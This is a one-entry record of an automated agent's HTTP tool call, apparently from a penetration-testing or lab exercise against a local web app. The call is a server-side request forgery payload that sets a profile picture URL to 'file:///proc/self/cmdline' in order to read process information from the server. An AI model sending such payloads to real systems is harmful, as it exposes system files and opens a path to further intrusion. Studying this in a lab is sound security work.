# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if server fetches cmdline and saves to /static/uploads/cmdline","directly_call_identifier":"ssrf_read_cmdline","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3QxIn0.asvjmw.Yvw2Ra09_CuTb1hyRMijqXHKFn0","https":"auto","method":"POST","post-params":"first_name=Test\u0026last_name=User\u0026email=test1@example.com\u0026profile_picture_url=file:///proc/self/cmdline","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32807/profile"}}
```

